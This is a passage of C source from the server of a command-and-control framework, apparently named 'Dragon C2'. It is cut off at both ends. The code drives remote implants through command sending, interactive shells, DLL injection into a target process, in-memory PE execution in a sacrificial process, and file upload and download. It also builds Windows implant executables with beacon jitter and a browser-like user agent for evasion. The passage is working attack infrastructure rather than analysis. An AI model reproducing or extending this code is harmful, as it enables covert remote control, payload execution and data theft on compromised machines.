        if (file_send_packet(nexthop, dst, level, target_id,
                                "0x18", chunk_buf, 4 + n) != 0) {
            cmd_printf("[ERROR] Send chunk %u failed\n", chunk_idx);
            goto done;
        }
        chunk_idx++;
    }

    /* 0x19: END */
    if (file_send_packet(nexthop, dst, level, target_id, "0x19", &total_size, 8) != 0) {
        cmd_printf("[ERROR] Send END failed\n");
        goto done;
    }
    cmd_printf("[UPLOAD] Complete: %llu byte sent\n", (unsigned long long)total_size);

done:
    fclose(fp);
}

/* =========================================================================
 * send_file_download_request  (DOWNLOAD: client -> server)
 *
 * Asks client to send a file. Sends 0x14 with remote path.
 * Client reads file and sends 0x15 chunks + 0x16 end.
 * Server writes chunks to local file in handle_connection.
 * ====================================================================== */
void send_file_download_request(int port, int level, const char *target_id, const char *remote_path, const char *local_path) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *ls = head_listeners;
    while(ls && !(ls->port == port && ls->occupied && ls->client)) {
        ls = ls->next;
    }
    pthread_mutex_unlock(&list_mutex);
    if(!ls) {
        cmd_printf("[-] No client found on port %d\n", port);
        return;
    }
    CLIENT *nexthop = ls->client;
    CLIENT *dst = NULL;
    if(level > 1) {
        dst = return_client_by_id(target_id);
        if(!dst) {
            cmd_printf("[-] No client %s found\n", target_id);
            return;
        }
    }
    CLIENT *target = (level > 1) ? dst : nexthop;
    if (target->xfer_dl_active) {
        cmd_printf("[ERROR] Download in progress for this client\n");
        return;
    }
    target->xfer_dl_fp = fopen(local_path, "wb");
    if (!target->xfer_dl_fp) {
        perror("[ERROR] fopen");
        return;
    }
    strncpy(target->xfer_dl_local, local_path, sizeof(target->xfer_dl_local) - 1);
    target->xfer_dl_bytes = 0;
    target->xfer_dl_active = 1;

    PACKET_DRAGON pkt = {0};
    strcpy(pkt.opCode, "0x14");
    pkt.target_level = level;
    strncpy(pkt.target_id, target_id, ID_LEN - 1);
    size_t max_path = (level > 1 && dst)
                ? sizeof(pkt.payload) - TAG_LEN - 1
                : sizeof(pkt.payload) - 1;
    strncpy(pkt.payload, remote_path, max_path);
    pkt.payload[max_path] = '\0';
    pkt.payload_size = (uint16_t)strlen(pkt.payload);

    if (level > 1 && dst) {
        uint16_t bl = 0;
        uint8_t tmp_dl[PLAINTEXT_SIZE];
        memcpy(tmp_dl, pkt.payload, pkt.payload_size);
        if (dragon_encryption_blob(dst->key_tx, dst->iv_tx, &dst->tx_ctr, tmp_dl, pkt.payload_size, (uint8_t*)pkt.payload, &bl) != 0) {
            cmd_printf("[ERROR] Encrypt 0x14 start download failed\n");
            fclose(target->xfer_dl_fp);
            target->xfer_dl_fp = NULL;
            target->xfer_dl_active = 0;
            return;
        }
        pkt.payload_size = bl;
    }
    if (send_packet(nexthop->conn, nexthop->trans,
                             nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx,
                             &nexthop->tx_epoch, &pkt) == 0) {
        cmd_printf("[DOWNLOAD] Request sent: %s -> %s\n", remote_path, local_path);
    } else {
        cmd_printf("[ERROR] Sending download request 0x14 failed\n");
        fclose(target->xfer_dl_fp);
        target->xfer_dl_fp = NULL;
        target->xfer_dl_active = 0;
    }
}

/* =========================================================================
 * send_exec_memory
 *
 * Sends a PE to the client for in-memory execution. Protocol:
 *   0x1E -> start (PE size)
 *   0x20 -> args chunks (if any) + empty terminator
 *   0x1F -> PE data chunks × N
 * Client detects native/.NET from PE header and runs it in a sacrificial process. Output comes back as 0x02.
 * ====================================================================== */
void send_exec_memory(int port, int level, const char *target_id,
                       const char *local_path, const char *args)
{
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *ls = head_listeners;
    while (ls && !(ls->port == port && ls->occupied && ls->client))
        ls = ls->next;
    pthread_mutex_unlock(&list_mutex);
 
    if (!ls) {
        cmd_printf("[-] No client on port %d\n", port);
        return;
    }
 
    CLIENT *nexthop = ls->client;
    CLIENT *dst     = NULL;
    if (level > 1) {
        dst = return_client_by_id(target_id);
        if (!dst) {
            cmd_printf("[ERROR] Client %s not found\n", target_id);
            return;
        }
    }
 
    FILE *fp = fopen(local_path, "rb");
    if (!fp) {
        perror("[ERROR] fopen");
        return;
    }
    fseek(fp, 0, SEEK_END);
    uint64_t total_size = (uint64_t)ftell(fp);
    rewind(fp);
 
    cmd_printf("[EXEC] File: %s (%llu byte)\n",
           local_path, (unsigned long long)total_size);
 
    /* -- 0x1B: START [1 byte reserved][8 byte PE size] -- */
    uint8_t start[9] = {0};
    start[0] = 0;  
    memcpy(start + 1, &total_size, 8);
 
    if (file_send_packet(nexthop, dst, level, target_id,
                          "0x1B", start, sizeof start) != 0) {
        cmd_printf("[ERROR] Invio 0x1B failed\n");
        fclose(fp);
        return;
    }
    cmd_printf("[EXEC] 0x1B START sent\n");
 
    if (args && strlen(args) > 0) {
        const char *ap  = args;
        size_t      rem = strlen(args);
 
        while (rem > 0) {
            size_t chunk = rem > FILE_CHUNK_SIZE ? FILE_CHUNK_SIZE : rem;
            if (file_send_packet(nexthop, dst, level, target_id,
                                  "0x1D", ap, chunk) != 0) {
                cmd_printf("[ERROR] Sending args chunk failed\n");
                fclose(fp);
                return;
            }
            ap  += chunk;
            rem -= chunk;
        }
        if (file_send_packet(nexthop, dst, level, target_id,
                              "0x1D", "", 0) != 0) {
            cmd_printf("[ERROR] Sending args terminator failed\n");
            fclose(fp);
            return;
        }
        cmd_printf("[EXEC] 0x1D ARGS sent (%zu byte)\n", strlen(args));
    }
 
    /* -- C: CHUNK × N -- */
    uint8_t  chunk_buf[4 + FILE_CHUNK_SIZE];
    uint32_t chunk_idx = 0;
    size_t   n;
 
    while ((n = fread(chunk_buf + 4, 1, FILE_CHUNK_SIZE, fp)) > 0) {
        uint32_t idx_le = chunk_idx;
        memcpy(chunk_buf, &idx_le, 4);
 
        if (file_send_packet(nexthop, dst, level, target_id,
                              "0x1C", chunk_buf, 4 + n) != 0) {
            cmd_printf("[ERROR] Chunk %u failed\n", chunk_idx);
            break;
        }
        chunk_idx++;
    }
 
    fclose(fp);
    cmd_printf("[EXEC] PE sent (%u chunk) -> execution started into the client\n",
           chunk_idx);
}

/* =========================================================================
 * Utility
 * ====================================================================== */

/* =========================================================================
 * trim_newline
 *
 * Removes trailing \n and \r from a string.
 * ====================================================================== */
void trim_newline(char *str) {
    size_t len = strlen(str);
    if (len > 0 && str[len-1] == '\n') str[len-1] = '\0';
}

/* =========================================================================
 * load_server_key
 *
 * Reads the 32-byte X25519 private key from server_priv.bin.
 * Called once at startup. Exits if file is missing.
 * ====================================================================== */
void load_server_key(void) {
    FILE *f = fopen("server_priv.bin", "rb");
    if (!f || fread(server_priv, 1, 32, f) != 32) {
        fprintf(stderr, "Cannot read server_priv.bin\n");
        exit(EXIT_FAILURE);
    }
    fclose(f);
}

/* =========================================================================
 * File-based Malleable Profile
 *
 * Loads/saves a malleable_profile_t from/to a text file (profile.conf).
 * Format: key = value, one per line. Lines starting with # are comments.
 * Used by the 'generate' command to avoid hardcoded profile values.
 * ====================================================================== */

#define PROFILE_CONF_PATH "profile.conf"

static int g_profile_loaded = 0;

static void str_trim(char *s)
{
    char *end = s + strlen(s) - 1;
    while (end >= s && (*end == ' ' || *end == '\t' || *end == '\n' || *end == '\r'))
        *end-- = '\0';
    char *start = s;
    while (*start == ' ' || *start == '\t')
        start++;
    if (start != s)
        memmove(s, start, strlen(start) + 1);
}

static int profile_load_from_file(const char *path, malleable_profile_t *p)
{
    profile_set_defaults(p);

    FILE *f = fopen(path, "r");
    if (!f)
        return -1;

    char line[1024];
    int count = 0;

    while (fgets(line, sizeof(line), f)) {
        str_trim(line);
        if (line[0] == '#' || line[0] == '\0')
            continue;

        char *eq = strchr(line, '=');
        if (!eq)
            continue;

        *eq = '\0';
        char *key = line;
        char *val = eq + 1;
        str_trim(key);
        str_trim(val);

        if (strcmp(key, "beacon_interval_s") == 0)
            p->beacon_interval_s = (uint16_t)atoi(val);
        else if (strcmp(key, "jitter_pct") == 0)
            p->jitter_pct = (uint8_t)atoi(val);
        else if (strcmp(key, "reconnect_delay_ms") == 0)
            p->reconnect_delay_ms = (uint16_t)atoi(val);
        else if (strcmp(key, "http_user_agent") == 0)
            strncpy(p->http_user_agent, val, MP_USER_AGENT_MAX - 1);
        else if (strcmp(key, "http_content_type") == 0)
            strncpy(p->http_content_type, val, MP_CONTENT_TYPE_MAX - 1);
        else if (strcmp(key, "http_path_data") == 0)
            strncpy(p->http_path_data, val, MP_PATH_MAX - 1);
        else if (strcmp(key, "http_path_hs") == 0)
            strncpy(p->http_path_hs, val, MP_PATH_MAX - 1);
        else if (strcmp(key, "http_extra_headers") == 0)
            strncpy(p->http_extra_headers, val, MP_EXTRA_HEADERS_MAX - 1);
        else if (strcmp(key, "smb_pipe_name") == 0)
            strncpy(p->smb_pipe_name, val, MP_PIPE_NAME_MAX - 1);
        else if (strcmp(key, "dns_domain") == 0)
            strncpy(p->dns_domain, val, MP_DNS_DOMAIN_MAX - 1);
        else if (strcmp(key, "dns_poll_ms") == 0)
            p->dns_poll_ms = (uint16_t)atoi(val);
        else if (strcmp(key, "pkt_pad_min") == 0)
            p->pkt_pad_min = (uint16_t)atoi(val);
        else if (strcmp(key, "pkt_pad_max") == 0)
            p->pkt_pad_max = (uint16_t)atoi(val);
        else
            cmd_printf("[PROFILE] unknown key: '%s'\n", key);

        count++;
    }

    fclose(f);
    cmd_printf("[PROFILE] loaded %d settings from %s\n", count, path);
    return 0;
}

static void profile_reload(void)
{
    if (profile_load_from_file(PROFILE_CONF_PATH, &g_profile) == 0)
        g_profile_loaded = 1;
    else
        cmd_printf("[PROFILE] %s not found, using defaults\n", PROFILE_CONF_PATH);
}

static int profile_save_default(const char *path)
{
    FILE *f = fopen(path, "r");
    if (f) {
        fclose(f);
        return 0;
    }

    int fd = open(path, O_WRONLY | O_CREAT | O_EXCL, 0666);
    if (fd < 0) return -1;
    f = fdopen(fd, "w");
    if (!f) {
        cmd_printf("[PROFILE] cannot create %s\n", path);
        return -1;
    }

    fprintf(f,
        "# Dragon C2 - Malleable Profile Configuration\n"
        "# Edit before running 'generate'. Future GUI will use this file.\n"
        "#\n"
        "# Lines starting with # are comments.\n"
        "# Format: key = value\n"
        "\n"
        "# -- Beacon behavior --\n"
        "beacon_interval_s = 20\n"
        "jitter_pct = 20\n"
        "reconnect_delay_ms = 5000\n"
        "\n"
        "# -- HTTP / HTTPS --\n"
        "http_user_agent = Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/120.0.0.0 Safari/537.36\n"
        "http_content_type = application/octet-stream\n"
        "http_path_data = /c2\n"
        "http_path_hs = /c2/hs\n"
        "http_extra_headers = \n"
        "\n"
        "# -- SMB --\n"
        "smb_pipe_name = dragon_pipe\n"
        "\n"
        "# -- DNS --\n"
        "dns_domain = \n"
        "dns_poll_ms = 3000\n"
    );

    fclose(f);
    cmd_printf("[PROFILE] created default %s\n", path);
    return 0;
}

/* =========================================================================
 * generate_client
 *
 * Cross-compiles a Windows client from the server using CMake and
 * the MinGW toolchain. Writes client_config.h via CMake's
 * configure_file, copies server_pub.h into the client source tree,
 * and builds the client executable. Requires x86_64-w64-mingw32-gcc
 * and MinGW dependencies in deps/mingw64/.
 * ====================================================================== */

#define CLIENT_SRC_DIR  "./client"
#define OUTPUT_DIR      "./output"

static void generate_client(const char *transport, int level, const char *host, int port,
                            const char *father_ip, int father_port,
                            const char *listener_name,
                            const malleable_profile_t *profile) {
    FILE *f = fopen("server_pub.h", "r");
    if (!f) {
        cmd_printf("[ERROR] server_pub.h not found - run keygen first\n");
        return;
    }
    fclose(f);

    char cp_cmd[512];
    snprintf(cp_cmd, sizeof cp_cmd, "cp server_pub.h %s/", CLIENT_SRC_DIR);
    if (system(cp_cmd) != 0) {
        cmd_printf("[ERROR] Failed to copy server_pub.h to %s/\n", CLIENT_SRC_DIR);
        return;
    }

    mkdir(OUTPUT_DIR, 0755);

    char cwd[512];
    if (!getcwd(cwd, sizeof cwd)) {
        cmd_printf("[ERROR] Cannot get working directory\n");
        return;
    }

    char cmd[4096];

    snprintf(cmd, sizeof cmd,
        "cmake -S %s -B %s/build "
        "-DCMAKE_TOOLCHAIN_FILE=%s/cmake/mingw-w64-toolchain.cmake "
        "-DCLIENT_LEVEL=%d "
        "-DSERVER_IP=%s "
        "-DSERVER_PORT=%d "
        "-DFATHER_IP=%s "
        "-DFATHER_PORT=%d "
        "-DFATHER_LISTENER_NAME=\\\"%s\\\" "
        "-DUPSTREAM_TRANSPORT=%s "
        "-DBEACON_INTERVAL=%d "
        "-DDNS_DOMAIN=%s "
        "-DDNS_POLL_MS=%d "
        "-DJITTER_PCT=%d "
        "-DRECONNECT_DELAY_MS=%d "
        "-DHTTP_USER_AGENT=\"%s\" "
        "-DHTTP_CONTENT_TYPE=\"%s\" "
        "-DHTTP_PATH_DATA=\"%s\" "
        "-DHTTP_PATH_HS=\"%s\" "
        "-DHTTP_EXTRA_HEADERS=\"%s\" "
        "-DSMB_PIPE_NAME=\"%s\" "
        "-DFATHER_LISTENER_NAME=\"%s\" "
        "&& cmake --build %s/build 2>&1",
        CLIENT_SRC_DIR, OUTPUT_DIR,
        cwd,
        level, host, port, father_ip, father_port, listener_name,
        transport,
        profile->beacon_interval_s,
        profile->dns_domain,
        profile->dns_poll_ms,
        profile->jitter_pct,
        profile->reconnect_delay_ms,
        profile->http_user_agent,
        profile->http_content_type,
        profile->http_path_data,
        profile->http_path_hs,
        profile->http_extra_headers,
        profile->smb_pipe_name,
        listener_name,
        OUTPUT_DIR);

    if (strcmp(transport, "dns") == 0)
        cmd_printf("[GENERATE] Building client (level=%d, %s, domain=%s, resolver=%s:%d, beacon=%ds)\n",
            level, transport, profile->dns_domain,
            (level == 1) ? host : father_ip,
            (level == 1) ? port : father_port,
            profile->beacon_interval_s);
    else
        cmd_printf("[GENERATE] Building client (level=%d, %s, %s:%d, beacon=%ds)\n",
            level, transport,
            (level == 1) ? host : father_ip,
            (level == 1) ? port : father_port,
            profile->beacon_interval_s);
    fflush(stdout);

    FILE *proc = popen(cmd, "r");
    if (!proc) {
        cmd_printf("[ERROR] Failed to run cmake\n");
        return;
    }

    char line[512];
    while (fgets(line, sizeof line, proc))
        cmd_printf("  %s", line);

    int status = pclose(proc);
    if (status == 0) {
        char final_name[512];
        /* use the IP the client will actually connect to in the filename:
           L1 connects to host (server), L2+ connects to father_ip */
        const char *name_ip = (level == 1) ? host : father_ip;
        int name_port = (level == 1) ? port : father_port;
        if (strcmp(transport, "smb") == 0)
            snprintf(final_name, sizeof final_name,
                     "%s/client_L%d_%s_%s_%s.exe",
                     OUTPUT_DIR, level, transport, name_ip, profile->smb_pipe_name);
        else
            snprintf(final_name, sizeof final_name,
                     "%s/client_L%d_%s_%s_%d.exe",
                     OUTPUT_DIR, level, transport, name_ip, name_port);
        char mv_cmd[1024];
        snprintf(mv_cmd, sizeof mv_cmd,
                 "cp %s/build/client.exe %s", OUTPUT_DIR, final_name);
        system(mv_cmd);
        cmd_printf("[GENERATE] Success: %s\n", final_name);
    } else {
        cmd_printf("[GENERATE] Failed (exit %d)\n", status);
    }
}

/* =========================================================================
 * print_help_commands
 *
 * Prints all available commands with usage.
 * ====================================================================== */
void print_help_commands() {
    cmd_printf("Commands:\n");
    cmd_printf("  start <name> <proto> <port>           - Start listener\n");
    cmd_printf("  stop <name>                           - Stop listener\n");
    cmd_printf("  list                                  - List active listeners\n");
    cmd_printf("  listeners                             - List all active listeners\n");
    cmd_printf("  clients                               - List connected clients\n");
    cmd_printf("  send <port> <level> <id> <cmd>        - Send command\n");
    cmd_printf("  shell <port> <level> <id>             - Interactive shell\n");
    cmd_printf("  shell_dll <port> <pid> <dll> <level>  - Shell via DLL injection\n");
    cmd_printf("  stlistener <port> <level> <id> <name> <lport> <proto>  - Start client listener\n");
    cmd_printf("  stlistener <port> <level> <id> <name> smb              - Start SMB listener\n");
    cmd_printf("  stop_listener <port> <level> <id> <name>               - Stop client listener\n");
    cmd_printf("  listlisteners <port> <level> <id>     - List client listeners\n");
    cmd_printf("  listroutes <port> <level> <id>        - List client routes\n");
    cmd_printf("  uploads <port> <level> <id> <local_file_path> <remote_file_path> - Uploads file to client\n");
    cmd_printf("  downloads <port> <level> <id> <remote_file_path> <local_file_path> - Downloads file to client\n");
    cmd_printf("  execmem <port> <level> <id> <path> [args] - Exec PE in memory\n");
    cmd_printf("  execmem_id <id> <path> [args]            - Exec PE in memory (auto-resolve port/level)\n");
    cmd_printf("  generate <transport> <level> <ip> <port> <name_listener> - Build client\n");
    cmd_printf("  generate smb <level> <father_ip> <father_id> <name_listener> - Build SMB client (multi-level only)\n");
    cmd_printf("  profile_reload                        - Get current profile from %s\n", PROFILE_CONF_PATH);
    cmd_printf("  profile                               - Show current profile from memory\n");
    cmd_printf("  profile_init                          - Create default %s\n", PROFILE_CONF_PATH);
    cmd_printf("  disconnect_client <id>                 - Force disconnect a client\n");
    cmd_printf("  remove_client <id>                    - Remove client from list\n");
    cmd_printf("  exit                                  - Exit\n");
    cmd_printf("  help                                  - This help\n");
}

/* =========================================================================
 * handle_command
 *
 * Runs a single operator command. Used by both the interactive prompt
 * and the control socket (via the task queue worker pool).
 * Output goes to cmd_printf which writes to a thread-local stream
 * when called from a worker, or to stdout from the main thread.
 * Must be thread-safe (use per-resource locks, not a global mutex).
 * ====================================================================== */
static void handle_command(const char *command) {
    if (strncmp(command, "start", 5) == 0) {
        char lname[32] = {0}, proto[32] = {0};
        int  port = 0;
        int sn = sscanf(command, "start %31s %31s %d", lname, proto, &port);
        if (strcmp(proto, "smb") == 0) {
            cmd_printf("[ERROR] SMB listeners run on clients only (use stlistener)\n");
        } else if (sn == 3) {
            profile_reload();
            if (strcmp(proto, "http") == 0)
                http_server_set_paths(g_profile.http_path_data,
                                      g_profile.http_path_hs);
            else if (strcmp(proto, "https") == 0)
                https_server_set_paths(g_profile.http_path_data,
                                       g_profile.http_path_hs);
            else if (strcmp(proto, "dns") == 0)
                dns_server_set_domain(g_profile.dns_domain);
            if (start_listen_on_port(lname, proto, port, &g_profile) != 0)
                cmd_printf("Failed to start listener\n");
            else {
                char ev[128];
                snprintf(ev, sizeof(ev), "listener_started:%s:%s:%d", lname, proto, port);
                ctrl_push_event(ev);
            }
        } else {
            cmd_printf("Usage: start <name> <proto> <port>\n");
        }
    } else if (strncmp(command, "stop ", 5) == 0 && strncmp(command, "stop_", 5) != 0) {
        char stop_name[32];
        if (sscanf(command, "stop %31s", stop_name) == 1) {
            stop_listen_on_port(stop_name);
            char ev[128];
            snprintf(ev, sizeof(ev), "listener_stopped:%s", stop_name);
            ctrl_push_event(ev);
        } else {
            cmd_printf("Usage: stop <name>\n");
        }

    } else if (strcmp(command, "list") == 0) {
        list_listeners();

    } else if (strcmp(command, "clients") == 0) {
        list_clients();

    } else if (strncmp(command, "send", 4) == 0) {
        int  port, level;
        char target_id[ID_LEN] = {0};
        char *rest = (char *)command + 4;
        while (*rest == ' ') rest++;
        port = strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;
        level = strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;
        int id_len = 0;
        while (id_len < ID_LEN-1 && *rest && *rest != ' ')
            target_id[id_len++] = *rest++;
        target_id[id_len] = '\0';
        while (*rest == ' ') rest++;
        if (port && level && *rest) {
            send_command_to_client(port, level, target_id, rest);
            char ev[512];
            snprintf(ev, sizeof(ev), "command_sent:%s:%s", target_id, rest);
            ctrl_push_event(ev);
        } else
            cmd_printf("Usage: send <port> <level> <id> <cmd>\n");

    } else if (strncmp(command, "shell", 5) == 0 && strncmp(command, "shell_dll", 9) != 0) {
        int  port, level;
        char id[ID_LEN];
        if (sscanf(command, "shell %d %d %40s",
                    &port, &level, id) == 3) {
            char ev[128];
            snprintf(ev, sizeof(ev), "shell_opened:%s", id);
            ctrl_push_event(ev);
            interactive_shell(port, level, id);
            snprintf(ev, sizeof(ev), "shell_closed:%s", id);
            ctrl_push_event(ev);
        }

    } else if (strncmp(command, "shell_dll", 9) == 0) {
        int  port, pid, level;
        char dll_path[256];
        if (sscanf(command, "shell_dll %d %d %255s %d",
                    &port, &pid, dll_path, &level) == 4) {
            send_dll_to_client(port, pid, dll_path, level);
            char ev[512];
            snprintf(ev, sizeof(ev), "dll_injected:%d:%s", pid, dll_path);
            ctrl_push_event(ev);
        }

    } else if (strncmp(command, "stlistener", 10) == 0) {
        int  port, level, listener_port = 0;
        char transport_type[16] = {0};
        char name[32] = {0};
        char id[ID_LEN] = {0};
        int n = sscanf(command,
                    "stlistener %d %d %40s %31s %d %15s",
                    &port, &level, id, name,
                    &listener_port, transport_type);
        if (n == 6) {
            send_start_listener_to_client(port, level, id, listener_port, transport_type, name);
            char ev[256];
            snprintf(ev, sizeof(ev), "remote_listener_started:%s:%s:%s:%d", id, name, transport_type, listener_port);
            ctrl_push_event(ev);
        } else if (n == 4 && strcmp(name, "smb") != 0) {
            char maybe_proto[16] = {0};
            if (sscanf(command, "stlistener %*d %*d %*s %*s %15s", maybe_proto) == 1
                && strcmp(maybe_proto, "smb") == 0) {
                send_start_listener_to_client(port, level, id, 445, "smb", name);
                char ev[256];
                snprintf(ev, sizeof(ev), "remote_listener_started:%s:%s:smb:445", id, name);
                ctrl_push_event(ev);
            } else {
                cmd_printf("Usage: stlistener <port> <level> <id> <name> <lport> <proto>\n");
                cmd_printf("       stlistener <port> <level> <id> <name> smb\n");
            }
        } else {
            cmd_printf("Usage: stlistener <port> <level> <id> <name> <lport> <proto>\n");
            cmd_printf("       stlistener <port> <level> <id> <name> smb\n");
        }

    } else if (strncmp(command, "stop_listener", 13) == 0) {
        int  port, level;
        char id[ID_LEN] = {0};
        char name[32] = {0};
        if (sscanf(command, "stop_listener %d %d %40s %31s",
                    &port, &level, id, name) == 4) {
            send_stop_listener_to_client(port, level, id, name);
            char ev[256];
            snprintf(ev, sizeof(ev), "remote_listener_stopped:%s:%s", id, name);
            ctrl_push_event(ev);
        } else {
            cmd_printf("Usage: stop_listener <port> <level> <id> <name>\n");
        }

    } else if (strncmp(command, "listlisteners", 13) == 0) {
        char client_id[ID_LEN];
        int  level, port;
        if (sscanf(command, "listlisteners %d %d %40s",
                    &port, &level, client_id) == 3)
            send_req_listeners(port, level, client_id);
        else
            cmd_printf("Usage: listlisteners <port> <level> <id>\n");

    } else if (strncmp(command, "listroutes", 10) == 0) {
        char client_id[ID_LEN];
        int  level, port;
        if (sscanf(command, "listroutes %d %d %40s",
                    &port, &level, client_id) == 3)
            send_req_routes(port, level, client_id);
        else
            cmd_printf("Usage: listroutes <port> <level> <id>\n");

    } else if (strncmp(command, "uploads", 7) == 0) {
        int  port = 0, level = 0;
        char id[ID_LEN] = {0};
        char lpath[512] = {0};
        char rpath[512] = {0};

        char *rest = (char *)command + 7;
        while (*rest == ' ') rest++;
        port = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;
        level = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;

        int i = 0;
        while (*rest && *rest != ' ' && i < ID_LEN - 1)
            id[i++] = *rest++;
        id[i] = '\0';
        while (*rest == ' ') rest++;

        int li = 0;
        if (*rest == '\'') {
            rest++;
            while (*rest && *rest != '\'' && li < 511) lpath[li++] = *rest++;
            if (*rest == '\'') rest++;
        } else {
            while (*rest && *rest != ' ' && li < 511) lpath[li++] = *rest++;
        }
        lpath[li] = '\0';
        while (*rest == ' ') rest++;

        int ri = 0;
        if (*rest == '\'') {
            rest++;
            while (*rest && *rest != '\'' && ri < 511) rpath[ri++] = *rest++;
            if (*rest == '\'') rest++;
        } else {
            while (*rest && *rest != ' ' && ri < 511) rpath[ri++] = *rest++;
        }
        rpath[ri] = '\0';

        if (port && level && id[0] && lpath[0] && rpath[0]) {
            send_file_to_client(port, level, id, lpath, rpath);
            char ev[1024];
            snprintf(ev, sizeof(ev), "file_upload:%s:%s->%s", id, lpath, rpath);
            ctrl_push_event(ev);
        } else
            cmd_printf("Usage: uploads <port> <level> <id> <local_path> <remote_path>\n");
    } else if (strncmp(command, "downloads", 9) == 0) {
        int  port = 0, level = 0;
        char id[ID_LEN] = {0};
        char rpath[512] = {0};
        char lpath[512] = {0};

        char *rest = (char *)command + 9;
        while (*rest == ' ') rest++;
        port = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;
        level = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;

        int i = 0;
        while (*rest && *rest != ' ' && i < ID_LEN - 1)
            id[i++] = *rest++;
        id[i] = '\0';
        while (*rest == ' ') rest++;

        int ri = 0;
        if (*rest == '\'') {
            rest++;
            while (*rest && *rest != '\'' && ri < 511) rpath[ri++] = *rest++;
            if (*rest == '\'') rest++;
        } else {
            while (*rest && *rest != ' ' && ri < 511) rpath[ri++] = *rest++;
        }
        rpath[ri] = '\0';
        while (*rest == ' ') rest++;

        int li = 0;
        if (*rest == '\'') {
            rest++;
            while (*rest && *rest != '\'' && li < 511) lpath[li++] = *rest++;
            if (*rest == '\'') rest++;
        } else {
            while (*rest && *rest != ' ' && li < 511) lpath[li++] = *rest++;
        }
        lpath[li] = '\0';

        if (port && level && id[0] && rpath[0] && lpath[0]) {
            send_file_download_request(port, level, id, rpath, lpath);
            char ev[1024];
            snprintf(ev, sizeof(ev), "file_download:%s:%s->%s", id, rpath, lpath);
            ctrl_push_event(ev);
        } else
            cmd_printf("Usage: downloads <port> <level> <id> <remote_path> <local_path>\n");
    } else if (strncmp(command, "execmem_id ", 11) == 0) {
        /* execmem_id <id> <local_path> [args]
         * Like execmem but resolves port/level from the client ID,
         * same as 'exec' does for regular commands. Used by the
         * teamserver so it does not need to know port/level. */
        char em_target_id[ID_LEN] = {0};
        char em_lpath[512] = {0};
        char *em_rest = (char *)command + 11;
        while (*em_rest == ' ') em_rest++;

        int em_ei = 0;
        while (em_ei < ID_LEN-1 && *em_rest && *em_rest != ' ')
            em_target_id[em_ei++] = *em_rest++;
        em_target_id[em_ei] = '\0';
        while (*em_rest == ' ') em_rest++;

        int em_li = 0;
        if (*em_rest == '\'') {
            em_rest++;
            while (*em_rest && *em_rest != '\'' && em_li < 511) em_lpath[em_li++] = *em_rest++;
            if (*em_rest == '\'') em_rest++;
        } else {
            while (*em_rest && *em_rest != ' ' && em_li < 511) em_lpath[em_li++] = *em_rest++;
        }
        em_lpath[em_li] = '\0';
        while (*em_rest == ' ') em_rest++;

        if (!em_target_id[0] || !em_lpath[0]) {
            cmd_printf("Usage: execmem_id <id> <local_path> [args]\n");
        } else {
            CLIENT *target = return_client_by_id(em_target_id);
            if (!target) {
                cmd_printf("[ERROR] Client %s not found\n", em_target_id);
            } else {
                int level = target->level;
                CLIENT *hop = target;
                while (hop && hop->level > 1)
                    hop = return_client_by_id(hop->father);

                if (!hop) {
                    cmd_printf("[ERROR] Cannot resolve L1 hop for %s\n", em_target_id);
                } else {
                    ListeningSocket *ls = head_listeners;
                    while (ls && ls->client != hop) ls = ls->next;
                    if (!ls) {
                        cmd_printf("[ERROR] No listener found for client\n");
                    } else {
                        cmd_printf("[EXEC] execmem_id  id=%s  port=%d level=%d  path=%s\n",
                                   em_target_id, ls->port, level, em_lpath);
                        send_exec_memory(ls->port, level, em_target_id,
                                         em_lpath, em_rest[0] ? em_rest : NULL);
                        char em_ev[1024];
                        snprintf(em_ev, sizeof(em_ev), "exec_memory:%s:%s", em_target_id, em_lpath);
                        ctrl_push_event(em_ev);
                    }
                }
            }
        }
    } else if (strncmp(command, "execmem", 7) == 0) {
        int  port = 0, level = 0;
        char id[ID_LEN] = {0};
        char lpath[512] = {0};

        char *rest = (char *)command + 7;
        while (*rest == ' ') rest++;
        port = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;
        level = (int)strtol(rest, &rest, 10);
        while (*rest == ' ') rest++;

        int i = 0;
        while (*rest && *rest != ' ' && i < ID_LEN - 1)
            id[i++] = *rest++;
        id[i] = '\0';
        while (*rest == ' ') rest++;

        int li = 0;
        if (*rest == '\'') {
            rest++;
            while (*rest && *rest != '\'' && li < 511) lpath[li++] = *rest++;
            if (*rest == '\'') rest++;
        } else {
            while (*rest && *rest != ' ' && li < 511) lpath[li++] = *rest++;
        }
        lpath[li] = '\0';
        while (*rest == ' ') rest++;

        if (port && level && id[0] && lpath[0]) {
            send_exec_memory(port, level, id, lpath, *rest ? rest : NULL);
            char ev[1024];
            snprintf(ev, sizeof(ev), "exec_memory:%s:%s", id, lpath);
            ctrl_push_event(ev);
        } else
            cmd_printf("Usage: execmem <port> <level> <id> <local_path> [args]\n");
    } else if (strncmp(command, "generate", 8) == 0) {
        char transport[16] = {0};
        char ip[256] = {0};
        char father_id[ID_LEN] = {0};
        int level = 0, port = 0;

        char listener_name[32] = {0};
        int n = sscanf(command, "generate %15s %d %255s %d %40s %31s",
                       transport, &level, ip, &port, father_id, listener_name);
        int is_smb = (strcmp(transport, "smb") == 0);

        /* for L1 with 5 tokens the sscanf puts listener_name into father_id
           (the 5th slot) and listener_name stays empty -- fix it here */
        if (n == 5 && level == 1 && !is_smb) {
            strncpy(listener_name, father_id, sizeof(listener_name) - 1);
            listener_name[sizeof(listener_name) - 1] = '\0';
            father_id[0] = '\0';
        }

        if (is_smb && level <= 1) {
            cmd_printf("[ERROR] SMB is multi-level only (level >= 2)\n");
            cmd_printf("Usage: generate smb <level> <father_ip> <father_id>\n");

        } else if (is_smb && n < 3) {
            cmd_printf("Usage: generate smb <level> <father_ip> <father_id>\n");

        } else if (is_smb) {
            char re_fid[ID_LEN] = {0};
            sscanf(command, "generate %*s %*d %*s %40s %31s", re_fid, listener_name);
            strncpy(father_id, re_fid, sizeof(father_id) - 1);
            port = 445;

